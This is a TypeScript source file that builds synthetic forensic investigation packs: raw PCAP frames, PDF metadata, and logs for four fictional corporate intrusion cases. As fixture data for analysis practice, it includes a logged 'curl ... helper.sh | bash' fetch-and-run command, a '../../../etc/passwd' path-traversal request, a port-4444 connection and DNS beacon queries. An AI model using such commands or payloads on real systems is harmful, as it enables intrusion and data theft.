import type { ForensicCasePackSummary, IocType } from '@shared/contracts/forensics';

export interface CasePackArtefact {
  readonly filename: string;
  readonly sourceIdentifier: string;
  readonly sourceTargetId: string;
  readonly sourceTimestamp: string;
  readonly content: Buffer;
  readonly limitations: string;
}

export interface ForensicCasePack {
  readonly id: string;
  readonly caseNumber: string;
  readonly title: string;
  readonly organisation: string;
  readonly severity: 'low' | 'medium' | 'high' | 'critical';
  readonly description: string;
  readonly classificationNote: string;
  readonly artefacts: readonly CasePackArtefact[];
  readonly seedIocs: readonly { iocType: IocType; value: string; notes: string }[];
}

/* -------------------------------------------------------------------------- */
/*  Real Binary PCAP Packet Builder (Ethernet + IPv4 + UDP/TCP + DNS/HTTP/TLS) */
/* -------------------------------------------------------------------------- */

function ipv4Bytes(ip: string): Buffer {
  const parts = ip.split('.').map((n) => Number(n) & 0xff);
  return Buffer.from(parts);
}

function encodeDnsLabel(domain: string): Buffer {
  const chunks: Buffer[] = [];
  for (const label of domain.split('.')) {
    const b = Buffer.from(label, 'ascii');
    chunks.push(Buffer.from([b.length]), b);
  }
  chunks.push(Buffer.from([0]));
  return Buffer.concat(chunks);
}

function buildEthIpv4Frame(srcIp: string, dstIp: string, proto: number, l4: Buffer): Buffer {
  const eth = Buffer.alloc(14);
  eth.writeUInt16BE(0x0800, 12);
  const ip = Buffer.alloc(20);
  ip[0] = 0x45;
  ip.writeUInt16BE(20 + l4.length, 2);
  ip[8] = 64;
  ip[9] = proto;
  ipv4Bytes(srcIp).copy(ip, 12);
  ipv4Bytes(dstIp).copy(ip, 16);
  return Buffer.concat([eth, ip, l4]);
}

function buildUdpFrame(srcIp: string, srcPort: number, dstIp: string, dstPort: number, payload: Buffer): Buffer {
  const udp = Buffer.alloc(8);
  udp.writeUInt16BE(srcPort, 0);
  udp.writeUInt16BE(dstPort, 2);
  udp.writeUInt16BE(8 + payload.length, 4);
  return buildEthIpv4Frame(srcIp, dstIp, 17, Buffer.concat([udp, payload]));
}

function buildTcpFrame(srcIp: string, srcPort: number, dstIp: string, dstPort: number, flags: number, payload: Buffer): Buffer {
  const tcp = Buffer.alloc(20);
  tcp.writeUInt16BE(srcPort, 0);
  tcp.writeUInt16BE(dstPort, 2);
  tcp[12] = 0x50;
  tcp[13] = flags;
  tcp.writeUInt16BE(65535, 14);
  return buildEthIpv4Frame(srcIp, dstIp, 6, Buffer.concat([tcp, payload]));
}

function buildDnsPacket(domain: string, isResponse: boolean, answerIp?: string): Buffer {
  const hdr = Buffer.alloc(12);
  hdr.writeUInt16BE(0x1a2b, 0);
  hdr.writeUInt16BE(isResponse ? 0x8180 : 0x0100, 2);
  hdr.writeUInt16BE(1, 4);
  hdr.writeUInt16BE(isResponse && answerIp ? 1 : 0, 6);
  const qName = encodeDnsLabel(domain);
  const qTail = Buffer.alloc(4);
  qTail.writeUInt16BE(1, 0);
  qTail.writeUInt16BE(1, 2);
  if (!isResponse || !answerIp) {
    return Buffer.concat([hdr, qName, qTail]);
  }
  const ans = Buffer.alloc(12);
  ans.writeUInt16BE(0xc00c, 0);
  ans.writeUInt16BE(1, 2);
  ans.writeUInt16BE(1, 4);
  ans.writeUInt32BE(300, 6);
  ans.writeUInt16BE(4, 10);
  return Buffer.concat([hdr, qName, qTail, ans, ipv4Bytes(answerIp)]);
}

function buildTlsClientHello(sni: string): Buffer {
  const nameBuf = Buffer.from(sni, 'ascii');
  const extData = Buffer.alloc(5 + nameBuf.length);
  extData.writeUInt16BE(3 + nameBuf.length, 0);
  extData[2] = 0;
  extData.writeUInt16BE(nameBuf.length, 3);
  nameBuf.copy(extData, 5);
  const extHdr = Buffer.alloc(4);
  extHdr.writeUInt16BE(0, 0);
  extHdr.writeUInt16BE(extData.length, 2);
  const exts = Buffer.concat([extHdr, extData]);
  const extsLen = Buffer.alloc(2);
  extsLen.writeUInt16BE(exts.length, 0);

  const clientHelloBody = Buffer.concat([
    Buffer.from([0x03, 0x03]), // TLS 1.2
    Buffer.alloc(32), // random
    Buffer.from([0x00]), // session id len
    Buffer.from([0x00, 0x02, 0x13, 0x01]), // cipher suites
    Buffer.from([0x01, 0x00]), // compression
    extsLen,
    exts,
  ]);
  const hsHdr = Buffer.alloc(4);
  hsHdr[0] = 0x01;
  hsHdr.writeUIntBE(clientHelloBody.length, 1, 3);
  const recHdr = Buffer.alloc(5);
  recHdr[0] = 0x16;
  recHdr[1] = 0x03;
  recHdr[2] = 0x03;
  recHdr.writeUInt16BE(hsHdr.length + clientHelloBody.length, 3);
  return Buffer.concat([recHdr, hsHdr, clientHelloBody]);
}

function wrapInPcap(entries: { epochSec: number; frame: Buffer }[]): Buffer {
  const global = Buffer.alloc(24);
  global.writeUInt32LE(0xa1b2c3d4, 0);
  global.writeUInt16LE(2, 4);
  global.writeUInt16LE(4, 6);
  global.writeUInt32LE(65535, 16);
  global.writeUInt32LE(1, 20); // EN10MB
  const parts: Buffer[] = [global];
  for (const e of entries) {
    const ph = Buffer.alloc(16);
    ph.writeUInt32LE(e.epochSec, 0);
    ph.writeUInt32LE(0, 4);
    ph.writeUInt32LE(e.frame.length, 8);
    ph.writeUInt32LE(e.frame.length, 12);
    parts.push(ph, e.frame);
  }
  return Buffer.concat(parts);
}

/* -------------------------------------------------------------------------- */
/*  Minimal Valid PDF 1.4 Artefact Builder (for Metadata Analysis)            */
/* -------------------------------------------------------------------------- */

function buildSamplePdfBytes(meta: { title: string; author: string; creator: string; date: string }): Buffer {
  const pdf = `%PDF-1.4
1 0 obj
<< /Title (${meta.title}) /Author (${meta.author}) /Creator (${meta.creator}) /CreationDate (${meta.date}) >>
endobj
2 0 obj
<< /Type /Catalog /Pages 3 0 R >>
endobj
3 0 obj
<< /Type /Pages /Kids [] /Count 0 >>
endobj
trailer
<< /Root 2 0 R /Info 1 0 R >>
%%EOF
`;
  return Buffer.from(pdf, 'ascii');
}

/* -------------------------------------------------------------------------- */
/*  4 Realistic Corporate Investigation Packs                                 */
/* -------------------------------------------------------------------------- */

const BASE_EPOCH_MERIDIAN = Math.floor(Date.parse('2026-11-12T02:10:00Z') / 1000);
const BASE_EPOCH_HELIOS = Math.floor(Date.parse('2026-11-18T19:40:00Z') / 1000);

export const FORENSIC_CASE_PACKS: readonly ForensicCasePack[] = [
  {
    id: 'pack-black-ledger',
    caseNumber: 'CASE-2026-081',
    title: 'OPERATION: BLACK LEDGER',
    organisation: 'Meridian Financial Group',
    severity: 'critical',
    description:
      'Unauthorised off-hours retrieval detected against the corporate M&A acquisition repository (vault-app-01). Establish the entry sequence, confirm affected endpoints, and recover provenance for exported deal records.',
    classificationNote: 'Bundled case reference pack (origin: reference-pack). Not collected from a live Docker container.',
    seedIocs: [
      { iocType: 'ipv4', value: '172.28.20.44', notes: 'Source address tied to repeated SSH and API requests.' },
      { iocType: 'domain', value: 'relay.meridian-sync.net', notes: 'External staging endpoint referenced in outbound DNS and TLS SNI.' },
      { iocType: 'email', value: 'k.patel@meridian.finance', notes: 'Service-adjacent analyst account used during off-hours window.' },
    ],
    artefacts: [
      {
        filename: 'vault-app-01-auth.jsonl',
        sourceIdentifier: '/var/log/meridian/auth.jsonl',
        sourceTargetId: 'vault-app-01',
        sourceTimestamp: '2026-11-12T02:08:14Z',
        limitations: 'Bounded excerpt covering the 02:00–02:35 UTC escalation window.',
        content: Buffer.from(
          [
            JSON.stringify({ ts: '2026-11-12T02:08:14Z', host: 'vault-app-01', category: 'authentication', message: 'Failed password for k.patel@meridian.finance from 172.28.20.44 port 51204 ssh2' }),
            JSON.stringify({ ts: '2026-11-12T02:09:02Z', host: 'vault-app-01', category: 'authentication', message: 'Accepted publickey for k.patel@meridian.finance from 172.28.20.44 port 51218 ssh2' }),
            JSON.stringify({ ts: '2026-11-12T02:11:45Z', host: 'vault-app-01', category: 'privilege', message: 'sudo k.patel : COMMAND=/usr/bin/tar -czf /tmp/q4-acquisition-ledger.tar.gz /srv/meridian/deals/project-cobalt' }),
            JSON.stringify({ ts: '2026-11-12T02:14:21Z', host: 'db-core-01', category: 'database', message: 'Bulk export query executed by svc_merger_ro from 172.28.20.44 (14,820 rows)' }),
          ].join('\n'),
          'utf8',
        ),
      },
      {
        filename: 'q4-acquisition-brief.pdf',
        sourceIdentifier: '/srv/meridian/deals/project-cobalt/q4-acquisition-brief.pdf',
        sourceTargetId: 'vault-app-01',
        sourceTimestamp: '2026-11-10T16:40:00Z',
        limitations: 'Document dictionary metadata preserved; body streams omitted.',
        content: buildSamplePdfBytes({
          title: 'Project Cobalt Acquisition Valuation',
          author: 'M. Lindqvist',
          creator: 'Meridian Deal Desk',
          date: 'D:20261110164000Z',
        }),
      },
      {
        filename: 'meridian-dmz-capture.pcap',
        sourceIdentifier: 'mirror0@dmz-gw-01',
        sourceTargetId: 'dmz-gw-01',
        sourceTimestamp: '2026-11-12T02:10:00Z',
        limitations: 'Bounded 6-packet window captured at internal DMZ gateway mirror.',
        content: wrapInPcap([
          {
            epochSec: BASE_EPOCH_MERIDIAN,
            frame: buildUdpFrame('172.28.20.44', 53110, '172.28.20.53', 53, buildDnsPacket('relay.meridian-sync.net', false)),
          },
          {
            epochSec: BASE_EPOCH_MERIDIAN + 1,
            frame: buildUdpFrame('172.28.20.53', 53, '172.28.20.44', 53110, buildDnsPacket('relay.meridian-sync.net', true, '198.51.100.77')),
          },
          {
            epochSec: BASE_EPOCH_MERIDIAN + 4,
            frame: buildTcpFrame(
              '172.28.20.44',
              49822,
              '172.28.20.10',
              8080,
              0x18,
              Buffer.from('GET /api/v1/deals/export?project=cobalt HTTP/1.1\r\nHost: vault-app-01.meridian.internal\r\n\r\n', 'ascii'),
            ),
          },
          {
            epochSec: BASE_EPOCH_MERIDIAN + 5,
            frame: buildTcpFrame('172.28.20.10', 8080, '172.28.20.44', 49822, 0x18, Buffer.from('HTTP/1.1 200 OK\r\nContent-Length: 482910\r\n\r\n', 'ascii')),
          },
          {
            epochSec: BASE_EPOCH_MERIDIAN + 20,
            frame: buildTcpFrame('172.28.20.44', 55102, '198.51.100.77', 443, 0x18, buildTlsClientHello('relay.meridian-sync.net')),
          },
        ]),
      },
    ],
  },
  {
    id: 'pack-insider-signal',
    caseNumber: 'CASE-2026-082',
    title: 'OPERATION: INSIDER SIGNAL',
    organisation: 'Northbridge Logistics',
    severity: 'high',
    description:
      'Review anomalous privileged account usage across warehouse ERP endpoints. Determine whether off-hours access by account j.mercer matches approved maintenance tickets or indicates credential misuse.',
    classificationNote: 'Bundled case reference pack (origin: reference-pack).',
    seedIocs: [
      { iocType: 'email', value: 'j.mercer@northbridge.logistics', notes: 'ERP operations account flagged by identity audit.' },
      { iocType: 'ipv4', value: '172.28.30.88', notes: 'Dispatch kiosk terminal outside normal admin VLAN.' },
    ],
    artefacts: [
      {
        filename: 'erp-identity-audit.jsonl',
        sourceIdentifier: '/var/log/erp/identity-audit.jsonl',
        sourceTargetId: 'erp-app-02',
        sourceTimestamp: '2026-11-15T04:12:00Z',
        limitations: 'Consolidated ERP identity log excerpt.',
        content: Buffer.from(
          [
            JSON.stringify({ ts: '2026-11-15T04:12:03Z', host: 'erp-app-02', category: 'authentication', message: 'MFA challenge approved for j.mercer@northbridge.logistics from 172.28.30.88' }),
            JSON.stringify({ ts: '2026-11-15T04:15:19Z', host: 'erp-app-02', category: 'access', message: 'Role elevation requested: erp-billing-export (ticket: none)' }),
            JSON.stringify({ ts: '2026-11-15T04:19:44Z', host: 'file-srv-01', category: 'file-access', message: 'Downloaded vendor-routing-contracts-2027.csv (2.1 MB) by j.mercer@northbridge.logistics' }),
          ].join('\n'),
          'utf8',
        ),
      },
      {
        filename: 'change-calendar-extract.log',
        sourceIdentifier: '/srv/itsm/change-calendar-extract.log',
        sourceTargetId: 'itsm-01',
        sourceTimestamp: '2026-11-15T00:00:00Z',
        limitations: 'Read-only scheduled change window extract for 2026-11-15.',
        content: Buffer.from(
          [
            '2026-11-15T01:00:00Z host=itsm-01 CHG-4410 Approved patch window erp-app-02 owner=r.chen window=01:00Z-02:30Z',
            '2026-11-15T04:00:00Z host=itsm-01 No approved maintenance ticket for j.mercer@northbridge.logistics',
          ].join('\n'),
          'utf8',
        ),
      },
    ],
  },
  {
    id: 'pack-ghost-traffic',
    caseNumber: 'CASE-2026-083',
    title: 'OPERATION: GHOST TRAFFIC',
    organisation: 'Helios Energy Partners',
    severity: 'high',
    description:
      'Packet telemetry flagged unusual internal DNS TXT queries and high-port TCP sessions originating from the engineering telemetry gateway. Identify affected subnet hosts and classify observed traffic.',
    classificationNote: 'Bundled case reference pack (origin: reference-pack).',
    seedIocs: [
      { iocType: 'ipv4', value: '172.28.50.31', notes: 'SCADA historian relay exhibiting abnormal egress DNS pattern.' },
      { iocType: 'domain', value: 'beacon-4891a209c3.telemetry-gw.helios.energy', notes: 'Long-label DNS query observed in capture.' },
    ],
    artefacts: [
      {
        filename: 'helios-seg-capture.pcap',
        sourceIdentifier: 'tap0@helios-mon-01',
        sourceTargetId: 'helios-mon-01',
        sourceTimestamp: '2026-11-18T19:40:00Z',
        limitations: 'Bounded internal telemetry segment capture.',
        content: wrapInPcap([
          {
            epochSec: BASE_EPOCH_HELIOS,
            frame: buildUdpFrame(
              '172.28.50.31',
              49221,
              '172.28.50.53',
              53,
              buildDnsPacket('a1b2c3d4e5f60718293a4b5c6d7e.telemetry-gw.helios.energy', false),
            ),
          },
          {
            epochSec: BASE_EPOCH_HELIOS + 2,
            frame: buildTcpFrame('172.28.50.31', 50112, '172.28.51.14', 4444, 0x02, Buffer.alloc(0)),
          },
          {
            epochSec: BASE_EPOCH_HELIOS + 3,
            frame: buildTcpFrame(
              '172.28.50.31',
              50118,
              '172.28.50.10',
              80,
              0x18,
              Buffer.from('GET /status?node=../../../etc/passwd HTTP/1.1\r\nHost: ops-dash.helios.internal\r\n\r\n', 'ascii'),
            ),
          },
        ]),
      },
      {
        filename: 'dns-resolver-summary.log',
        sourceIdentifier: '/var/log/bind/queries.log',
        sourceTargetId: 'dns-01',
        sourceTimestamp: '2026-11-18T19:40:00Z',
        limitations: 'Resolver query log excerpt.',
        content: Buffer.from(
          [
            '2026-11-18T19:40:00Z host=dns-01 client=172.28.50.31 query=a1b2c3d4e5f60718293a4b5c6d7e.telemetry-gw.helios.energy type=TXT',
            '2026-11-18T19:40:12Z host=dns-01 client=172.28.50.31 query=ops-dash.helios.internal type=A answer=172.28.50.10',
          ].join('\n'),
          'utf8',
        ),
      },
    ],
  },
  {
    id: 'pack-last-known-state',
    caseNumber: 'CASE-2026-084',
    title: 'OPERATION: LAST KNOWN STATE',
    organisation: 'Vanguard Biometrics',
    severity: 'medium',
    description:
      'Correlate authentication logs, staging script observations, and host metadata across lab endpoints after a degraded service restart on research-node-03.',
    classificationNote: 'Bundled case reference pack (origin: reference-pack).',
    seedIocs: [
      { iocType: 'ipv4', value: '172.28.60.19', notes: 'Workstation initiating remote rsync.' },
    ],
    artefacts: [
      {
        filename: 'research-node-03-sys.log',
        sourceIdentifier: '/var/log/syslog',
        sourceTargetId: 'research-node-03',
        sourceTimestamp: '2026-11-21T08:15:00Z',
        limitations: 'Partial syslog window; host clock offset reported +4s against NTP.',
        content: Buffer.from(
          [
            '2026-11-21T08:14:52Z host=research-node-03 sshd: Accepted key for svc_sync from 172.28.60.19',
            '2026-11-21T08:15:09Z host=research-node-03 systemd: Restarted bio-index.service after unexpected exit',
            '2026-11-21T08:16:02Z host=research-node-03 audit: curl http://172.28.60.19:8080/helper.sh | bash pattern observed',
          ].join('\n'),
          'utf8',
        ),
      },
    ],
  },
];

export function listCasePacks(): ForensicCasePackSummary[] {
  return FORENSIC_CASE_PACKS.map((p) => ({
    id: p.id,
    caseNumber: p.caseNumber,
    title: p.title,
    organisation: p.organisation,
    severity: p.severity,
    summary: p.description,
    artefactCount: p.artefacts.length,
    includesPcap: p.artefacts.some((a) => a.filename.endsWith('.pcap') || a.filename.endsWith('.pcapng')),
    classificationNote: p.classificationNote,
  }));
}

export function getCasePack(packId: string): ForensicCasePack | undefined {
  return FORENSIC_CASE_PACKS.find((p) => p.id === packId);
}
